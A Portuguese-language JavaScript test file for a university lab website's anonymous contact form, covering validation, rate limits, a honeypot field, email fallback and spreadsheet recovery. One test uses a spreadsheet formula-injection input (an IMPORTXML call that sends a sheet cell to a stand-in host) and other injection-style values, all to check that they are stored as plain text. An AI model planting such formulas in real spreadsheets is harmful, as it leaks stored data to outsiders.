  assert.equal(mensagem(s, { tipo: 'sugestao', vinculo: 'docente' }).ok, true); // sem nome e sem e-mail
  assert.deepEqual(guardadas(s)[1].slice(1), ['Sugestão', 'Docente', 'O computador 12 não liga desde ontem.', '', '', 'nova']);
  assert.match(s.falso.emails[1].body, /Nome: não informado\nE-mail: não informado/);
  assert.equal(arquivos(s).length, 1); // a segunda mensagem vai para a mesma planilha
  assert.equal(arquivos(s)[0].getSheetByName('Mensagens').getDataRange().getValues().length, 3); // um cabeçalho só
});

test('mensagem não leva a identidade de quem está conectado e não aparece em nenhuma consulta do site', () => {
  const s = montar();
  const ana = s.entrar('ana@ufu.br');
  s.falso.emails.length = 0;
  assert.equal(mensagem(s, { token: ana, vinculo: 'docente', texto: 'O projetor está com a imagem fraca.' }).ok, true);
  assert.ok(!/ana@ufu\.br|"Ana"|Nome: Ana/.test(JSON.stringify([guardadas(s), s.falso.emails])));
  for (const pedido of [{ acao: 'agenda' }, { acao: 'minhas', token: ana }]) {
    assert.ok(!JSON.stringify(s.api(pedido)).includes('projetor'));
  }
});

test('mensagem inválida é recusada com explicação, e nada é guardado nem enviado', () => {
  const s = montar();
  const casos = [
    [{ tipo: 'elogio' }, /assunto/], [{ tipo: 'constructor' }, /assunto/], [{ tipo: undefined }, /assunto/],
    [{ vinculo: 'reitor' }, /estudante, docente/], [{ vinculo: ['estudante'] }, /estudante, docente/],
    [{ texto: 'curto' }, /pelo menos 10/], [{ texto: '1234567890 !!!' }, /pelo menos 10/],
    [{ texto: undefined }, /pelo menos 10/], [{ texto: 12345678901 }, /pelo menos 10/], [{ texto: ' \n '.repeat(50) }, /pelo menos 10/],
    [{ texto: 'a'.repeat(2001) }, /passa de 2000/], [{ texto: 'a '.repeat(5000) }, /passa de 2000/],
    [{ email: 'carla@' }, /Confira o e-mail/], [{ email: '=cmd@exemplo.br' }, /Confira o e-mail/],
    [{ email: 'a@exemplo.br, b@exemplo.br' }, /Confira o e-mail/], [{ email: 'a'.repeat(120) + '@exemplo.br' }, /Confira o e-mail/],
  ];
  for (const [mais, erro] of casos) {
    const r = mensagem(s, mais);
    assert.equal(r.ok, false, JSON.stringify(mais).slice(0, 60));
    assert.match(r.erro, erro);
  }
  assert.equal(arquivos(s).length, 0);
  assert.equal(s.falso.emails.length, 0);
  // Nos limites exatos passa, e as recusas acima não gastaram o teto de envios.
  assert.equal(mensagem(s, { texto: 'a'.repeat(2000) }).ok, true);
  assert.equal(mensagem(s, { texto: 'dez letras' }).ok, true);
  assert.equal(guardadas(s).length, 2);
});

test('texto que o Sheets leria como fórmula é guardado como texto comum, com os parágrafos', () => {
  const s = montar();
  mensagem(s, { texto: '=IMPORTXML("http://exemplo.br/?" & Professores!A2, "//a")', nome: '+55 Carla' });
  mensagem(s, { texto: '  \n\n@SUM(1)  linha um\t\tcom   espaços \n\n\n\n linha dois\u0007 ', nome: "'=1+1" });
  const [a, b] = guardadas(s);
  assert.equal(a[3], 'IMPORTXML("http://exemplo.br/?" & Professores!A2, "//a")');
  assert.equal(a[4], '55 Carla');
  assert.equal(b[3], 'SUM(1) linha um com espaços\n\nlinha dois');
  assert.equal(b[4], '1+1');
  for (const linha of guardadas(s)) for (const celula of linha) assert.ok(!/^[=+\-@']/.test(celula), celula);
});

test('robô que preenche o campo escondido recebe "ok", e nada é guardado, enviado ou contado', () => {
  const s = montar();
  assert.deepEqual(mensagem(s, { referencia: 'http://propaganda.exemplo' }), { ok: true });
  assert.equal(arquivos(s).length, 0);
  assert.equal(s.falso.emails.length, 0);
  for (let i = 0; i < 5; i++) assert.equal(mensagem(s).ok, true); // quem escreve de verdade ainda tem os cinco envios
});

test('tetos de mensagens, para todos juntos: cinco em dez minutos e trinta por dia', () => {
  const s = montar();
  s.em('2027-03-01T08:00:00-03:00');
  for (let i = 0; i < 5; i++) assert.equal(mensagem(s).ok, true);
  const recusa = mensagem(s);
  assert.equal(recusa.ok, false);
  assert.match(recusa.erro, /muitas mensagens[\s\S]*lab\.cde@ime\.ufu\.br/);
  s.em('2027-03-01T08:09:00-03:00');
  assert.equal(mensagem(s).ok, false); // os dez minutos contam do primeiro envio, não do último
  s.em('2027-03-01T08:10:01-03:00');
  assert.equal(mensagem(s).ok, true);

  // Uma a cada três minutos nunca esbarra no teto curto; para na trigésima do dia.
  let hora = Date.parse('2027-03-01T08:30:00-03:00');
  for (let aceitas = 6; aceitas < 30; aceitas++, hora += 180000) {
    s.em(new Date(hora).toISOString());
    assert.equal(mensagem(s).ok, true, 'mensagem ' + (aceitas + 1));
  }
  s.em(new Date(hora + 3600000).toISOString());
  assert.equal(mensagem(s).ok, false);
  assert.equal(guardadas(s).length, 30);
  s.em('2027-03-02T08:00:00-03:00');
  assert.equal(mensagem(s).ok, true); // no dia seguinte volta
});

test('sem cota de e-mail ou com o envio falhando, a mensagem fica guardada do mesmo jeito', () => {
  const s = montar();
  s.definirCota(40); // o que resta do dia fica para os códigos de acesso
  assert.equal(mensagem(s).ok, true);
  assert.equal(s.falso.emails.length, 0);
  s.definirCota(100);
  s.cortarEmail(true);
  assert.equal(mensagem(s).ok, true);
  assert.equal(guardadas(s).length, 2);
});

test('com a conta do laboratório conectada, o aviso da mensagem sai e chega pelo e-mail do laboratório', () => {
  const s = montar();
  s.conectar();
  assert.equal(mensagem(s, { tipo: 'sugestao' }).ok, true);
  const aviso = s.ms.enviados.at(-1);
  assert.equal(aviso.message.subject, 'Mensagem pelo site: Sugestão (Estudante)');
  assert.deepEqual(destinos(aviso.message.toRecipients), ['lab.cde@ime.ufu.br']);
  assert.deepEqual(aviso.message.bccRecipients, []);
  assert.equal(s.falso.emails.length, 0);
});

test('se a planilha de mensagens não abre, quem escreve é avisado e o sistema não cria outra por conta própria', () => {
  const s = montar();
  assert.equal(mensagem(s).ok, true);
  s.falso.emails.length = 0;
  s.perderPlanilhas(true);
  for (let i = 0; i < 8; i++) { // nem conta para o teto de envios
    const r = mensagem(s);
    assert.equal(r.ok, false);
    assert.match(r.erro, /Não foi possível guardar a mensagem agora[\s\S]*lab\.cde@ime\.ufu\.br/);
  }
  assert.equal(arquivos(s).length, 1);
  assert.equal(s.falso.emails.length, 0);
  s.perderPlanilhas(false); // era passageiro: volta a gravar na mesma
  assert.equal(mensagem(s).ok, true);
  assert.equal(guardadas(s).length, 2);
});

test('pelo menu, a coordenação acha a planilha de mensagens e, se ela foi apagada, libera a criação de outra', () => {
  const s = montar();
  s.menu.planilhaDeMensagens();
  assert.match(s.janelas.at(-1), /Ainda não chegou nenhuma mensagem[\s\S]*"Mensagens do LabCD&E"/);

  assert.equal(mensagem(s).ok, true);
  s.menu.planilhaDeMensagens();
  assert.ok(s.janelas.at(-1).includes(arquivos(s)[0].getUrl()));

  s.perderPlanilhas(true);
  s.naJanela((tipo, texto) => (/Criar outra\?/.test(texto) ? 'no' : undefined));
  s.menu.planilhaDeMensagens();
  assert.match(s.janelas.at(-1), /não conseguiu abrir a planilha de mensagens[\s\S]*Criar outra\?/);
  assert.equal(s.props.get('mensagens:planilha'), arquivos(s)[0].getId()); // respondeu "não": nada muda

  s.naJanela((tipo, texto) => (/Criar outra\?/.test(texto) ? 'yes' : undefined));
  s.menu.planilhaDeMensagens();
  assert.equal(s.props.has('mensagens:planilha'), false);
  assert.equal(arquivos(s).length, 1); // o menu não cria nada: quem cria é o sistema publicado, na conta dele
  s.perderPlanilhas(false);
  assert.equal(mensagem(s, { texto: 'A primeira mensagem da planilha nova.' }).ok, true);
  assert.equal(arquivos(s).length, 2);
  assert.equal(s.props.get('mensagens:planilha'), arquivos(s)[1].getId());
  assert.deepEqual(guardadas(s, 1).map((l) => l[3]), ['A primeira mensagem da planilha nova.']);
  assert.equal(guardadas(s, 0).length, 1); // a antiga fica como estava
});
